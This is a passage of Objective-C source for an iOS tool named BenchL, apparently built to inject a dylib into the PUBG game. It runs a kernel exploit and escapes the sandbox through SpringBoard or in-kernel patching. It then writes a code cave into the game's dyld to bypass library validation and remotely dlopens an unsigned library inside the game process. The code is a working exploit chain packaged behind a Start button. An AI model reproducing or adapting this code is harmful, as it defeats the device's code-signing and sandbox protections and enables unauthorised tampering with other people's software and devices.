    if (!remote_read(dyldBase + sizeof(header), commands, commandSize)) {
        free(commands);
        return -5;
    }

    int count = 0;
    int foundText = 0;
    uintptr_t cursor = (uintptr_t)commands;
    uintptr_t commandsEnd = cursor + commandSize;

    while (cursor + sizeof(struct load_command) <= commandsEnd) {
        struct load_command *load = (struct load_command *)cursor;
        if (load->cmdsize < sizeof(struct load_command) ||
            cursor + load->cmdsize > commandsEnd) {
            break;
        }

        if (load->cmd == LC_SEGMENT_64) {
            struct segment_command_64 *segment = (struct segment_command_64 *)load;
            if (strncmp(segment->segname, "__TEXT", sizeof(segment->segname)) == 0) {
                uint64_t slide = dyldBase - segment->vmaddr;
                uint64_t segStart = slide + segment->vmaddr;
                if (segmentStart) *segmentStart = segStart;
                if (segmentSize) *segmentSize = segment->vmsize;

                uint32_t sectionCount = segment->nsects;
                struct section_64 *section = (struct section_64 *)(
                    (uint8_t *)segment + sizeof(struct segment_command_64));

                for (uint32_t i = 0; i < sectionCount; i++) {
                    uintptr_t sectionAddr = (uintptr_t)(section + i);
                    if (sectionAddr + sizeof(struct section_64) >
                        cursor + load->cmdsize) {
                        break;
                    }

                    if (count < sectionCapacity) {
                        blv_section_range_t *range = &sections[count++];
                        range->start = slide + section[i].addr;
                        range->end = range->start + section[i].size;
                        strlcpy(range->seg, section[i].segname, sizeof(range->seg));
                        strlcpy(range->name, section[i].sectname, sizeof(range->name));

                        if (strcmp(section[i].sectname, "__text") == 0) {
                            foundText = 1;
                            if (textStart) *textStart = range->start;
                            if (textSize) *textSize = section[i].size;
                        }
                    }
                }
            }
        }

        cursor += load->cmdsize;
    }

    free(commands);
    if (sectionCount) *sectionCount = count;
    return foundText ? 0 : -6;
}

static int blv_compare_sections(const void *a, const void *b) {
    const blv_section_range_t *ra = (const blv_section_range_t *)a;
    const blv_section_range_t *rb = (const blv_section_range_t *)b;
    if (ra->start < rb->start) return -1;
    if (ra->start > rb->start) return 1;
    return 0;
}

static bool blv_range_is_padding(uint64_t addr, size_t length) {
    if (length < 16 || (length & 3) != 0) return false;
    uint8_t bytes[32] = {0};
    if (length > sizeof(bytes)) length = sizeof(bytes);
    if (!remote_read(addr, bytes, length)) return false;

    for (size_t i = 0; i + 4 <= length; i += 4) {
        uint32_t word = 0;
        memcpy(&word, bytes + i, sizeof(word));
        if (word != 0 && word != BLV_NOP_INST) return false;
    }
    return true;
}

static uint64_t blv_find_section_gap_cave(blv_section_range_t *sections,
                                          int count,
                                          uint64_t segmentStart,
                                          uint64_t segmentSize) {
    if (!sections || count <= 0 || !segmentStart || segmentSize < 64) return 0;

    qsort(sections, count, sizeof(sections[0]), blv_compare_sections);
    uint64_t segmentEnd = segmentStart + segmentSize;
    uint64_t cursor = segmentStart;

    for (int i = 0; i < count; i++) {
        uint64_t nextStart = sections[i].start;
        uint64_t aligned = (cursor + 3) & ~3ULL;

        if (nextStart > aligned + 16 && nextStart <= segmentEnd) {
            if (blv_range_is_padding(aligned, 16)) return aligned;
        }

        if (sections[i].end > cursor) cursor = sections[i].end;
        if (cursor > segmentEnd) cursor = segmentEnd;
    }

    uint64_t aligned = (cursor + 3) & ~3ULL;
    if (segmentEnd > aligned + 16 && blv_range_is_padding(aligned, 16)) {
        return aligned;
    }
    return 0;
}

static uint64_t blv_find_nop_cave(uint64_t textStart, uint64_t textSize) {
    if (!textStart || textSize < 16 || textSize > 16ULL * 1024 * 1024) return 0;

    const size_t chunkSize = 0x4000;
    uint8_t *chunk = (uint8_t *)malloc(chunkSize);
    if (!chunk) return 0;

    uint64_t offset = 0;
    uint64_t result = 0;
    while (offset < textSize) {
        size_t available = chunkSize;
        if (offset + available > textSize) {
            available = (size_t)(textSize - offset);
        }

        if (remote_read(textStart + offset, chunk, available)) {
            for (size_t i = 0; i + 16 <= available; i += 4) {
                bool allNops = true;
                for (int j = 0; j < 4; j++) {
                    uint32_t word = 0;
                    memcpy(&word, chunk + i + j * 4, sizeof(word));
                    if (word != BLV_NOP_INST) {
                        allNops = false;
                        break;
                    }
                }
                if (allNops) {
                    result = textStart + offset + i;
                    break;
                }
            }
        }

        if (result || available < chunkSize) break;
        offset += chunkSize - 32;
    }

    free(chunk);
    return result;
}

static bool blv_protect_range(uint64_t taskPort,
                              uint64_t address,
                              uint64_t length,
                              vm_prot_t protection,
                              uint64_t pageSize,
                              const char *tag) {
    uint64_t start = address & ~(pageSize - 1);
    uint64_t end = (address + length + pageSize - 1) & ~(pageSize - 1);

    uint64_t posixProtection = (uint64_t)protection &
        (VM_PROT_READ | VM_PROT_WRITE | VM_PROT_EXECUTE);

    for (uint64_t page = start; page < end; page += pageSize) {
        uint64_t kr = do_remote_call_stable(20, "mach_vm_protect",
                                            taskPort, page, pageSize, 0,
                                            (uint64_t)protection,
                                            0,0,0);
        if (kr == 0) continue;

        // Some hardened configurations reject the Mach call but still accept
        // the equivalent POSIX protection change from inside the process.
        uint64_t mr = do_remote_call_stable(10, "mprotect",
                                            page, pageSize, posixProtection,
                                            0,0,0,0,0);
        if (mr == 0) {
            benchl_log(@"[LV] %@ page=0x%llx mach_vm_protect=%llu but mprotect(0x%llx) ok",
                       [NSString stringWithUTF8String:tag], page, kr, posixProtection);
            continue;
        }

        benchl_log(@"[LV] protect(%@) page=0x%llx prot=0x%x mach=%llu mprotect=%llu",
                   [NSString stringWithUTF8String:tag], page,
                   (unsigned)protection, kr, mr);
        return false;
    }
    return true;
}

static bool benchl_install_dyld_lv_bypass(void) {
    int pid = remote_call_current_pid();
    if (pid <= 0) {
        benchl_log(@"[LV] no active remote session");
        return false;
    }

    blv_log_csflags(pid);

    uint64_t taskPort = blv_remote_task_port();
    if (!taskPort) return false;

    uint64_t pageSize = blv_remote_page_size();
    benchl_log(@"[LV] remote page size=%llu", pageSize);

    uint64_t dyldBase = blv_remote_dyld_base(taskPort);
    if (!dyldBase) {
        benchl_log(@"[LV] cannot resolve remote dyld base");
        return false;
    }
    benchl_log(@"[LV] dyld base=0x%llx", dyldBase);

    uint64_t fcntlAddr = blv_find_fcntl_stub(dyldBase);
    if (!fcntlAddr) {
        benchl_log(@"[LV] dyld_fcntl syscall signature not found");
        return false;
    }

    uint32_t original[4] = {0};
    remote_read(fcntlAddr, original, sizeof(original));
    benchl_log(@"[LV] dyld_fcntl=0x%llx words=%08x %08x %08x %08x",
               fcntlAddr, original[0], original[1], original[2], original[3]);

    if (original[0] != 0xD2800B90u ||
        original[1] != 0xD4001001u ||
        original[2] != 0xD65F03C0u) {
        benchl_log(@"[LV] unexpected dyld_fcntl stub; refusing patch");
        return false;
    }

    uint64_t textStart = 0, textSize = 0;
    uint64_t segmentStart = 0, segmentSize = 0;
    blv_section_range_t sections[160];
    memset(sections, 0, sizeof(sections));
    int sectionCount = 0;

    int parseRc = blv_parse_text_sections(dyldBase, &textStart, &textSize,
                                          &segmentStart, &segmentSize,
                                          sections, 160, &sectionCount);
    benchl_log(@"[LV] Mach-O sections rc=%d count=%d __text=0x%llx+0x%llx __TEXT=0x%llx+0x%llx",
               parseRc, sectionCount, textStart, textSize,
               segmentStart, segmentSize);

    uint64_t cave = 0;
    if (parseRc == 0) {
        cave = blv_find_section_gap_cave(sections, sectionCount,
                                        segmentStart, segmentSize);
        if (cave) benchl_log(@"[LV] selected section-gap cave=0x%llx", cave);
    }

    if (!cave && textStart && textSize) {
        cave = blv_find_nop_cave(textStart, textSize);
        if (cave) benchl_log(@"[LV] selected __text NOP cave=0x%llx", cave);
    }

    if (!cave) {
        cave = blv_find_nop_cave(dyldBase, 0x80000);
        if (cave) benchl_log(@"[LV] selected fallback NOP cave=0x%llx", cave);
    }

    if (!cave) {
        benchl_log(@"[LV] no executable padding cave found");
        return false;
    }

    // Position-independent cave, 16 bytes:
    //  0: cmp x1, #98
    //  4: b.ne +8
    //  8: mov x0, #0
    // 12: ret
    uint32_t caveCode[4] = {
        0xF101883Fu,
        0x54000041u,
        0xD2800000u,
        0xD65F03C0u
    };

    // Patch the final ret at dyld_fcntl+8, after the real SVC has returned.
    uint64_t patchSite = fcntlAddr + 8;
    int64_t patchDelta = (int64_t)cave - (int64_t)patchSite;
    if ((patchDelta & 3) != 0 ||
        patchDelta < -(128LL * 1024 * 1024) ||
        patchDelta >= (128LL * 1024 * 1024)) {
        benchl_log(@"[LV] ret->cave delta invalid: %lld", patchDelta);
        return false;
    }
    uint32_t patchInstruction = 0x14000000u |
        ((uint32_t)(patchDelta / 4) & 0x03FFFFFFu);

    uint64_t stage = do_remote_call_stable(10, "malloc", 64, 0,0,0,0,0,0,0);
    if (!stage) {
        benchl_log(@"[LV] remote staging malloc failed");
        return false;
    }

    uint8_t blob[64] = {0};
    memcpy(blob + 0, caveCode, sizeof(caveCode));
    memcpy(blob + 32, &patchInstruction, sizeof(patchInstruction));
    if (!remote_write(stage, blob, sizeof(blob))) {
        benchl_log(@"[LV] cannot write patch staging buffer");
        do_remote_call_stable(5, "free", stage, 0,0,0,0,0,0,0);
        return false;
    }

    bool unprotected = blv_protect_range(taskPort, cave, sizeof(caveCode),
                                         VM_PROT_READ | VM_PROT_WRITE | VM_PROT_COPY,
                                         pageSize, "cave-rw") &&
                       blv_protect_range(taskPort, patchSite, 4,
                                         VM_PROT_READ | VM_PROT_WRITE | VM_PROT_COPY,
                                         pageSize, "fcntl-rw");
    if (!unprotected) {
        benchl_log(@"[LV] VM_PROT_COPY unprotect failed; no patch committed");
        do_remote_call_stable(5, "free", stage, 0,0,0,0,0,0,0);
        return false;
    }

    uint64_t copyCave = do_remote_call_stable(20, "memcpy",
                                              cave, stage, sizeof(caveCode),
                                              0,0,0,0,0);
    uint64_t copyPatch = do_remote_call_stable(20, "memcpy",
                                               patchSite, stage + 32, 4,
                                               0,0,0,0,0);
    benchl_log(@"[LV] memcpy cave=0x%llx fcntl=0x%llx", copyCave, copyPatch);

    // Compare through the target's virtual address space, not through the
    // local shmem alias, to catch COW/object mismatches.
    uint64_t cmpCave = do_remote_call_stable(20, "memcmp",
                                             cave, stage, sizeof(caveCode),
                                             0,0,0,0,0);
    uint64_t cmpPatch = do_remote_call_stable(20, "memcmp",
                                              patchSite, stage + 32, 4,
                                              0,0,0,0,0);
    bool verified = (cmpCave == 0 && cmpPatch == 0);
    benchl_log(@"[LV] verify memcmp cave=%llu patch=%llu (%s)",
               cmpCave, cmpPatch, verified ? "ok" : "mismatch");

    do_remote_call_stable(10, "sys_icache_invalidate",
                          cave, sizeof(caveCode), 0,0,0,0,0,0);
    do_remote_call_stable(10, "sys_icache_invalidate",
                          fcntlAddr, 16, 0,0,0,0,0,0);

    // Return both patched pages to the normal signed-code protection.
    blv_protect_range(taskPort, cave, sizeof(caveCode),
                      VM_PROT_READ | VM_PROT_EXECUTE,
                      pageSize, "cave-rx");
    blv_protect_range(taskPort, fcntlAddr, 16,
                      VM_PROT_READ | VM_PROT_EXECUTE,
                      pageSize, "fcntl-rx");

    do_remote_call_stable(10, "sys_icache_invalidate",
                          cave, sizeof(caveCode), 0,0,0,0,0,0);
    do_remote_call_stable(10, "sys_icache_invalidate",
                          fcntlAddr, 16, 0,0,0,0,0,0);

    do_remote_call_stable(5, "free", stage, 0,0,0,0,0,0,0);

    if (verified) {
        benchl_log(@"[LV] dyld F_CHECK_LV hook active at fcntl=0x%llx cave=0x%llx",
                   fcntlAddr, cave);
    }
    return verified;
}

static void benchl_flow(void) {
    benchl_log(@"=== BenchL start ===");
    benchl_log_device_info();
    benchl_log(@"kexploit_opa334 running...");
    int kres = kexploit_opa334();
    const char *kerr = kexploit_last_error();
    benchl_log(@"kexploit_opa334 -> %d error=%s", kres, (kerr && kerr[0]) ? kerr : "-");
    benchl_log_device_info();
    if (kres != 0) {
        benchl_log(@"kexploit failed; abort");
        return;
    }

    // 1) Lift sandbox. Prefer SpringBoard extension borrow (known safe path on this target).
    //    Avoid patch_sandbox_ext by default: it mutates sandbox extension structures in-kernel
    //    and has been observed to leave corrupted state on failure (kernel panic risk).
    benchl_log(@"lifting sandbox via SpringBoard borrow...");
    int sbx = -1;
    int sbInit = init_remote_call("SpringBoard", false);
    if (sbInit == 0) {
        sbx = escape_sbx_demo2_in_session();
        benchl_log(@"sandbox_extension -> %d", sbx);
        int sbDestroy = destroy_remote_call();
        benchl_log(@"SpringBoard remote call torn down -> %d", sbDestroy);
    } else {
        const char *rcErr = remote_call_last_error();
        benchl_log(@"SpringBoard init_remote_call -> %d error=%s", sbInit,
                   (rcErr && rcErr[0]) ? rcErr : "-");
        benchl_log(@"SpringBoard remote call failed; trying patch_sandbox_ext as last resort...");
        sbx = patch_sandbox_ext();
        if (sbx != 0 || check_sandbox_var_rw() != 0) {
            benchl_log(@"patch_sandbox_ext failed (%d); continuing anyways", sbx);
        } else {
            benchl_log(@"sandbox lifted via patch_sandbox_ext");
        }
    }

    // 2) Find real PUBG process executable from its bundle Info.plist.
    //    Prefer the installed bundle whose process is currently running.
    NSString *pubgBundleId = nil;
    NSString *pubgExecutable = benchl_find_pubg_bundle_executable(&pubgBundleId);
    if (pubgBundleId.length > 0) {
        benchl_log(@"PUBG bundle id=%@", pubgBundleId);
    }
    if (pubgExecutable.length > 0) {
        uint64_t beforeProc = benchl_find_proc_matching(pubgExecutable.UTF8String);
        if (beforeProc) {
            char pname[33] = {0};
            strlcpy(pname, proc_get_p_name(beforeProc), sizeof(pname));
            benchl_log(@"PUBG alive before stage: %s pid=%u", pname, kread32(beforeProc + off_proc_p_pid));
        } else {
            benchl_log(@"PUBG not alive before stage (executable=%@)", pubgExecutable);
        }
    } else {
        benchl_log(@"could not resolve PUBG bundle executable from Info.plist");
    }

    // 3) Stage Bench.dylib inside the game's own container.
    NSString *home = benchl_find_pubg_container(pubgBundleId);
    if (!home) {
        benchl_log(@"PUBG container not found");
        return;
    }
    NSString *src = [[[NSBundle mainBundle] bundlePath] stringByAppendingPathComponent:@"Frameworks/Bench.dylib"];
    NSData *dylib = [NSData dataWithContentsOfFile:src];
    if (dylib.length == 0) {
        benchl_log(@"missing Bench.dylib in bundle (%@)", src);
        return;
    }
    benchl_log(@"local dylib path=%@ bytes=%lu hash=%@", src, (unsigned long)dylib.length, benchl_sha256(dylib));
    NSString *stageDir = [home stringByAppendingPathComponent:@"Documents/.benchl"];
    NSError *err = nil;
    [[NSFileManager defaultManager] createDirectoryAtPath:stageDir
                             withIntermediateDirectories:YES
                                              attributes:nil
                                                   error:&err];
    NSString *dst = [stageDir stringByAppendingPathComponent:@"Bench.dylib"];
    err = nil;
    BOOL wrote = [dylib writeToFile:dst options:NSDataWritingAtomic error:&err];
    benchl_log(@"stage dylib (%lu bytes) -> %@ path=%@ err=%@ hash=%@",
               (unsigned long)dylib.length,
               wrote ? @"ok" : @"FAIL",
               dst,
               err ? err.localizedDescription : @"-",
               benchl_sha256(dylib));
    if (!wrote) return;
    NSDictionary<NSFileAttributeKey, id> *attrs = [[NSFileManager defaultManager] attributesOfItemAtPath:dst error:nil];
    NSNumber *diskSize = attrs[NSFileSize];
    if (diskSize) {
        NSData *diskData = [NSData dataWithContentsOfFile:dst];
        benchl_log(@"staged on-disk bytes=%llu hash=%@ readable=%@",
                   (unsigned long long)diskSize.unsignedLongLongValue,
                   benchl_sha256(diskData),
                   diskData ? @"yes" : @"no");
    }

    // 4) Remote dlopen inside the stock PUBG process.
    // Thử attach qua nhiều tên process có thể chạy trên iOS 18.5
    if (!benchl_try_attach_processes(pubgExecutable)) {
        benchl_log(@"PUBG process not running; abort");
        return;
    }
    benchl_log(@"remote call live in pid=%d", remote_call_current_pid());

    benchl_log(@"[LV] installing remote dyld library-validation bypass...");
    bool lvPatched = benchl_install_dyld_lv_bypass();
    benchl_log(@"[LV] bypass install result=%@; continuing to dlopen",
               lvPatched ? @"ok" : @"failed");

    uint64_t pathMem = remote_alloc_str(dst.UTF8String);
    if (!pathMem) {
        benchl_log(@"remote malloc failed");
        destroy_remote_call();
        return;
    }
    // Clear any stale loader error before the real dlopen.
    do_remote_call_stable(5, "dlerror", 0, 0, 0, 0, 0, 0, 0, 0);

    // RTLD_LAZY is 0x1 on Darwin, not 0. Passing 0 is not a valid RTLD flag.
    uint64_t handle = do_remote_call_stable(30, "dlopen", pathMem, RTLD_LAZY, 0, 0, 0, 0, 0, 0);
    benchl_log(@"remote dlopen (RTLD_LAZY=0x%x) -> 0x%llx", RTLD_LAZY, handle);
    if (handle) {
        do_remote_call_stable(5, "free", pathMem, 0, 0, 0, 0, 0, 0, 0);
        benchl_log(@"Bench.dylib loaded inside PUBG");
    } else {
        uint64_t errStr = do_remote_call_stable(10, "dlerror", 0, 0, 0, 0, 0, 0, 0, 0);
        if (errStr) {
            char buf[2048] = {0};
            if (remote_read(errStr, buf, sizeof(buf) - 1)) {
                benchl_log(@"dlerror: %s", buf);
            } else {
                benchl_log(@"dlerror at 0x%llx but remote_read failed", errStr);
            }
        } else {
            benchl_log(@"dlerror returned NULL after failed dlopen");
        }
        do_remote_call_stable(5, "free", pathMem, 0, 0, 0, 0, 0, 0, 0);
    }

    // Always tear the RemoteCall session down once we are done with it.
    // Otherwise the synthetic trojan thread, its exception ports on PUBG
    // threads, and g_RC_trojanMem stay behind in the game process and can
    // crash PUBG later (e.g. when Cyanide is suspended or killed).
    destroy_remote_call();
    benchl_log(@"=== flow end ===");
}

@implementation BenchLViewController {
    UITextView *_logView;
    UIButton *_startButton;
    UILabel *_statusLabel;
    BOOL _busy;
}

- (void)viewDidLoad {
    [super viewDidLoad];
    self.view.backgroundColor = [UIColor colorWithRed:0.05 green:0.06 blue:0.08 alpha:1.0];

    UILabel *title = [[UILabel alloc] init];
    title.text = @"BenchL";
    title.textColor = UIColor.whiteColor;
    title.font = [UIFont systemFontOfSize:30 weight:UIFontWeightHeavy];
    title.translatesAutoresizingMaskIntoConstraints = NO;
    [self.view addSubview:title];

    _statusLabel = [[UILabel alloc] init];
    _statusLabel.text = @"idle";
    _statusLabel.textColor = [UIColor colorWithWhite:0.75 alpha:1.0];
    _statusLabel.font = [UIFont monospacedSystemFontOfSize:12 weight:UIFontWeightMedium];
    _statusLabel.translatesAutoresizingMaskIntoConstraints = NO;
    [self.view addSubview:_statusLabel];

    _startButton = [UIButton buttonWithType:UIButtonTypeSystem];
    [_startButton setTitle:@"Start" forState:UIControlStateNormal];
    [_startButton setTitleColor:UIColor.blackColor forState:UIControlStateNormal];
    _startButton.titleLabel.font = [UIFont systemFontOfSize:18 weight:UIFontWeightBold];
    _startButton.backgroundColor = [UIColor colorWithRed:0.35 green:0.85 blue:0.45 alpha:1.0];
    _startButton.layer.cornerRadius = 12;
    _startButton.translatesAutoresizingMaskIntoConstraints = NO;
    [_startButton addTarget:self action:@selector(startTapped) forControlEvents:UIControlEventTouchUpInside];
    [self.view addSubview:_startButton];

    _logView = [[UITextView alloc] init];
    _logView.editable = NO;
    _logView.selectable = YES;
    _logView.backgroundColor = [UIColor colorWithWhite:0.10 alpha:1.0];
    _logView.textColor = [UIColor colorWithRed:0.65 green:0.95 blue:0.70 alpha:1.0];
    _logView.font = [UIFont monospacedSystemFontOfSize:11 weight:UIFontWeightRegular];
    _logView.layer.cornerRadius = 10;
    _logView.textContainerInset = UIEdgeInsetsMake(10, 8, 10, 8);
    _logView.translatesAutoresizingMaskIntoConstraints = NO;
    [self.view addSubview:_logView];
    g_bench_log_view = _logView;

    UILayoutGuide *safe = self.view.safeAreaLayoutGuide;
    [NSLayoutConstraint activateConstraints:@[
        [title.topAnchor constraintEqualToAnchor:safe.topAnchor constant:12],
        [title.leadingAnchor constraintEqualToAnchor:safe.leadingAnchor constant:20],

        [_statusLabel.topAnchor constraintEqualToAnchor:title.bottomAnchor constant:2],
        [_statusLabel.leadingAnchor constraintEqualToAnchor:title.leadingAnchor],

        [_startButton.topAnchor constraintEqualToAnchor:_statusLabel.bottomAnchor constant:14],
        [_startButton.leadingAnchor constraintEqualToAnchor:safe.leadingAnchor constant:20],
        [_startButton.trailingAnchor constraintEqualToAnchor:safe.trailingAnchor constant:-20],
        [_startButton.heightAnchor constraintEqualToConstant:52],

        [_logView.topAnchor constraintEqualToAnchor:_startButton.bottomAnchor constant:14],
        [_logView.leadingAnchor constraintEqualToAnchor:safe.leadingAnchor constant:20],
        [_logView.trailingAnchor constraintEqualToAnchor:safe.trailingAnchor constant:-20],
        [_logView.bottomAnchor constraintEqualToAnchor:safe.bottomAnchor constant:-12],
    ]];

    benchl_log(@"BenchL ready. Launch PUBG, then Start.");
}

- (void)startTapped {
    if (_busy) return;
    _busy = YES;
    _statusLabel.text = @"running...";
    _startButton.enabled = NO;
    log_session_begin();
    NSString *logPath = log_most_recent_session_path();
    benchl_log(@"log file: %@", logPath ?: @"(unavailable)");
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        benchl_flow();
        dispatch_async(dispatch_get_main_queue(), ^{
            self->_busy = NO;
            self->_startButton.enabled = YES;
            self->_statusLabel.text = @"done (see log)";
        });
    });
}
@end
